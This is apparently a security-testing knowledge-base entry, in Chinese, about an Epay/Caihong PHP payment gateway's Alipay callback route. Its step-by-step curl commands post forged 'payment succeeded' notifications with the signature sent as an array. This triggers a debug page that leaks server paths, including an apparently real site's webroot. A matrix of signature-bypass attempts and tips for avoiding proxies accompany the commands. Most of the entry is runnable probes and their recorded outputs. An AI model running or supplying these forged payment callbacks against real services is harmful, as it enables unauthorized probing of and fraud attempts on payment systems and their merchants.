# 支付通知 /pay/notify/{out_trade_no}/ sign[] → Alipay SDK TypeError 500 调试页

## 一句话结论
Epay/彩虹易支付系 PHP 网关的支付宝回调路由，把 `sign` 以**数组**形态提交，会在 Alipay 官方 SDK 的 `rsaPubilcVerify(string $sign)` 参数位抛未捕获 `TypeError`；PHP8 + ThinkPHP `app_debug=true` 时返回完整调试页，零凭据泄露 webroot 绝对路径与第三方 SDK 路径。该页同时坐实：**notify handler 在进入 trade_status 业务分叉之前先做 RSA2 公钥验签**，因此免支付置已付不成立。

## 前置条件
- 目标为 Epay/彩虹易支付系 PHP 聚合支付面板（本实例为 ThinkPHP + `cccyun/alipay-sdk`），回调路由形如 `/pay/notify/{out_trade_no}/`
- `app_debug=true`（生产未关）、PHP 8
- 需要**一个自己的真实单号**放在路径里（虚构单号会落到「订单不存在」分支，看不到类型崩溃）
- 零账号 / 零 Cookie / 零 Authorization
- **必须 `curl -sk --noproxy '*'` 直连**：该域走平台 mitm/HTTP 代理会 TLS EOF 或响应被改写，是最常见假阴性
- 串行间隔 ≥3s；整批控制在 10 发以内，只打自有单，不付款、不发起退款/结算/提现

## Step 0 · 基线（确认正常分支可达）
```bash
H='https://<pay-host>'; OID='<自有 out_trade_no>'
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
BODY="sign_type=RSA2&sign=$(printf 'A%.0s' $(seq 1 120))&notify_time=2026-11-12+15%3A50%3A00&notify_type=trade_status_sync&notify_id=2026111200222155012345678901&app_id=<真实app_id>&charset=UTF-8&version=1.0&trade_no=<19位trade_no>&out_trade_no=$OID&trade_status=TRADE_SUCCESS&total_amount=1.02&seller_id=<真实seller_id>&buyer_id=2088102177890123&gmt_payment=2026-11-12+15%3A50%3A00"

curl -sS -k --noproxy '*' -A "$UA" -X POST "https://$H/pay/notify/$OID/" \
  -H 'Content-Type: application/x-www-form-urlencoded' --data "$BODY" \
  -o b0.txt -w 'http=%{http_code} size=%{size_download}\n'; md5sum b0.txt; cat b0.txt
# 期望：200 / 4B / md5 e11185b6e35c1b767174dc988aa0f179 / 正文 fail
```

## Step 1 · 主判据：sign 传数组
```bash
curl -sS -k --noproxy '*' -A "$UA" -X POST "https://$H/pay/notify/$OID/" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data "sign_type=RSA2&sign%5B%5D=x&out_trade_no=$OID&trade_status=TRADE_SUCCESS&total_amount=1.02&app_id=<app_id>&seller_id=<seller_id>&trade_no=<trade_no>" \
  -o b1.txt -w 'http=%{http_code} size=%{size_download}\n'; md5sum b1.txt
grep -oE 'Alipay\\\\Aop\\\\AopClient::rsaPubilcVerify[^<]*' b1.txt
```
命中（本实例实测）：
- HTTP **500** / **6653B** / md5 `927a24a377f36519421cf40021c8f67c`
- 正文逐字：`Alipay\Aop\AopClient::rsaPubilcVerify(): Argument #2 ($sign) must be of type string, array given, called in /www/wwwroot/pay.dtyuedan.cn/vendor/cccyun/alipay-sdk/src/Aop/AopClient.php on line 280`

## Step 2 · 稳定性复测
同形重投一次，期望 **500 / 6653B / 同 md5**（本实例两次逐字节一致，非随机抖动）。

## Step 3 · 形态矩阵（证明验签门不可绕过，8 形态）
| # | sign_type | sign 形态 | trade_status | 其他 | 期望 |
|---|---|---|---|---|---|
| 1 | RSA2 | 120×A | TRADE_SUCCESS | 真实 app_id/seller_id | 200/4B `fail` |
| 2 | RSA2 | 缺 sign 参数 | TRADE_SUCCESS | — | 200/4B `fail`（无独立「缺少签名参数」分支） |
| 3 | MD5 | 32×0 | TRADE_SUCCESS | — | 200/4B `fail`（不降级 MD5） |
| 4 | 缺失 | 120×A | TRADE_SUCCESS | — | 200/4B `fail` |
| 5 | RSA2 | 空串 | TRADE_SUCCESS | — | 200/4B `fail` |
| 6 | RSA2 | **数组** | TRADE_SUCCESS | — | **500 调试页** |
| 7 | RSA2 | 120×A | TRADE_SUCCESS | app_id/seller_id 换任意值 | 200/4B `fail`（字段值不参与前置判定） |
| 8 | RSA2 | 120×A | WAIT_BUYER_PAY | — | 200/4B `fail`（验签前无 state 分叉） |
| 升级 | RSA2 | 120×A | TRADE_SUCCESS | total_amount 与自有单一致 | 200/4B `fail` |

全部 200 分支的 body 都是同一 4 字节 `fail`、同一 md5 —— 说明不是「参数缺失/签名格式/状态值」分支差异，而是统一验签失败。

## Step 4 · 订单状态回读（证明零写副作用）
```bash
curl -sS -k --noproxy '*' "https://<api-host>/api/orders/<orderNo>?lite=1" \
  -H "X-Site-Assertion: <现取 assertion>" -H "X-Site-Host: <品牌站域>" \
  -H "X-Order-Lookup-Token: <lookupToken>"
```
升级发后 8s 回读：`status`、`statusTime`、`paidAmount`、`paymentAmount` 全字段不变，唯一差异是 `serverTimeMs` → 订单状态零跃迁。

## 判据速查
| 观测 | 结论 |
|---|---|
| 标量 sign → 200/4B `fail` | notify 路由真实可达，走业务验签分支 |
| `sign[]=x` → 500/6.6KB 含 `rsaPubilcVerify ... array given` | 命中：PHP8 类型崩溃 + app_debug 调试页；**验签在业务分叉前执行** |
| 同形重投 md5 不变 | 稳定可复现 |
| 500 页体积/内容 ≠ 同域自定义软 404（如 200/2020B, md5 8fe11012…） | 是真实执行路径，不是兜底页 |
| 全部非数组形态同一 4B `fail` | 算法降级/空值/字段替换/状态旁路均无效 |
| 订单回读全字段不变 | 无写副作用，验签门真实生效 |

## 常见失败原因
1. **走代理**：TLS EOF / `000` / 响应被改写 → 必须 `--noproxy '*'`（python `trust_env=False`、`proxies={}`）。
2. **路径用了虚构单号**：会先命中「订单不存在」分支，看不到 TypeError；先用自有单。
3. **`sign[]` 未编码**：要写 `sign%5B%5D=x`（或 `sign[]=x` 但确保客户端不预解析）。
4. **PHP 7 环境**：报错文案不同（可能只是 `Array to string conversion`）；`Argument #2 ($sign) must be of type string, array given` 是 PHP 8 特征。
5. **app_debug 已关**：只回 500 通用页，无路径/源码，此时只剩 DoS 面，不构成本条信息泄露。
6. **打错域**：商户面板、`/api.php`、`/pay/notify/` 可能不在同一 host；本实例 notify 在支付网关域，订单回读在 API 域。

## 影响与边界
- 泄露项：webroot 绝对路径 `/www/wwwroot/<站点>`、第三方 SDK 目录 `vendor/cccyun/alipay-sdk`、类/方法签名 `AopClient::rsaPubilcVerify(string $sign)`、源码行号、`app_debug=true` 状态。可用于同源指纹、目录/路由推断与后续暴露面定位。
- **不构成验签绕过**：本批矩阵证明 notify 使用支付宝开放平台公钥做 RSA2 验签（不是商户可自算的 MD5 KEY），算法降级、空值折叠、字段替换、状态分支旁路四类全无效，订单状态零跃迁。
- 与同 host 的 `/api.php key[]` 调试页条目（kb#28188）是**不同端点、不同代码路径**（`Obsolete::verifyMerchant` vs `AopClient::rsaPubilcVerify`），本条额外证明支付回调验签门的位置与有效性；同族其他 notify 数组型调试页可参考 kb#27870 / kb#27274 的判据写法。